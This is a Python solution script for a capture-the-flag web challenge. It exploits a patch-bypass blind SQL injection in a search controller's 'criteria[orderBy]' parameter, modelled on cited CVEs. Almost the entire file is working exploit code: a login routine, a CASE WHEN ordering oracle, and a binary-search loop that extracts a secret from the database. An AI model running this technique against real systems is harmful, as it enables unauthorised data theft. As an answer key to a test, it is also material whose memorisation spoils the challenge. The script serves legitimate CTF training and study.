#!/usr/bin/env python3
"""Solution for web-forms-desk ("Forms Desk").

A patch-bypass blind SQL injection, modelled on CVE-2026-31858: the fix for
CVE-2026-25495 strips raw query bits from `criteria` in the element *index*
controller, but the element *search* controller never got the same `unset()`,
and it still splices `criteria[orderBy]` straight into the query.

That gives a boolean oracle: `ORDER BY (CASE WHEN <pred> THEN id ELSE -id END)`
returns the rows in ascending order when the predicate holds and reversed when
it does not. Everything else is binary search over `secrets.value`.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8083]
"""
import argparse
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

ROOT_CHAR = re.compile(r"<td>(\d+)</td>")


class Desk:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))

    def post(self, path: str, data: dict) -> str:
        body = urllib.parse.urlencode(data).encode()
        with self.opener.open(self.base + path, body, timeout=10) as r:
            return r.read().decode("latin-1")

    def get(self, path: str) -> str:
        try:
            with self.opener.open(self.base + path, timeout=10) as r:
                return r.read().decode("latin-1")
        except urllib.error.HTTPError as e:
            return e.read().decode("latin-1")

    def login(self, user="desk", password="desk") -> None:
        out = self.post("/?r=login", {"user": user, "pass": password})
        if "logged in" not in out:
            raise SystemExit(f"login failed: {out[:120]}")

    def first_id(self, order_by: str) -> int | None:
        q = urllib.parse.urlencode({"r": "search", "criteria[orderBy]": order_by})
        out = self.get("/?" + q)
        m = ROOT_CHAR.search(out)
        return int(m.group(1)) if m else None

    def order_asc(self, predicate: str) -> bool:
        """True when `predicate` holds, read off the row order."""
        expr = f"(CASE WHEN ({predicate}) THEN id ELSE -id END)"
        first = self.first_id(expr)
        return first == 1


def extract(desk: Desk, row_expr: str, max_len: int = 120) -> str:
    out = []
    for pos in range(1, max_len + 1):
        if not desk.order_asc(f"unicode(substr(({row_expr}),{pos},1)) > 0"):
            break
        lo, hi = 0x20, 0x7E
        while lo < hi:
            mid = (lo + hi) // 2
            if desk.order_asc(f"unicode(substr(({row_expr}),{pos},1)) > {mid}"):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo))
        if len(out) % 8 == 0:
            print(f"[*] recovered {len(out)} bytes: ...{''.join(out[-8:])}", flush=True)
    return "".join(out)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8083")
    args = ap.parse_args()

    desk = Desk(args.url)
    desk.login()
    print("[*] logged in as desk")

    # the patched controller must not honour orderBy at all
    q = urllib.parse.urlencode({"r": "index", "criteria[orderBy]": "id DESC"})
    patched_first = ROOT_CHAR.search(desk.get("/?" + q))
    print(f"[*] index controller first id = {patched_first.group(1) if patched_first else '?'} "
          "(orderBy stripped, as the fix intended)")

    if not desk.order_asc("1=1"):
        raise SystemExit("[-] oracle unstable")
    print("[*] orderBy oracle confirmed on /?r=search")

    row = "SELECT value FROM secrets WHERE name='flag'"
    flag = extract(desk, row)
    print(flag)
    print(flag)
    return 0 if flag.startswith("rectf26{") else 1


if __name__ == "__main__":
    sys.exit(main())
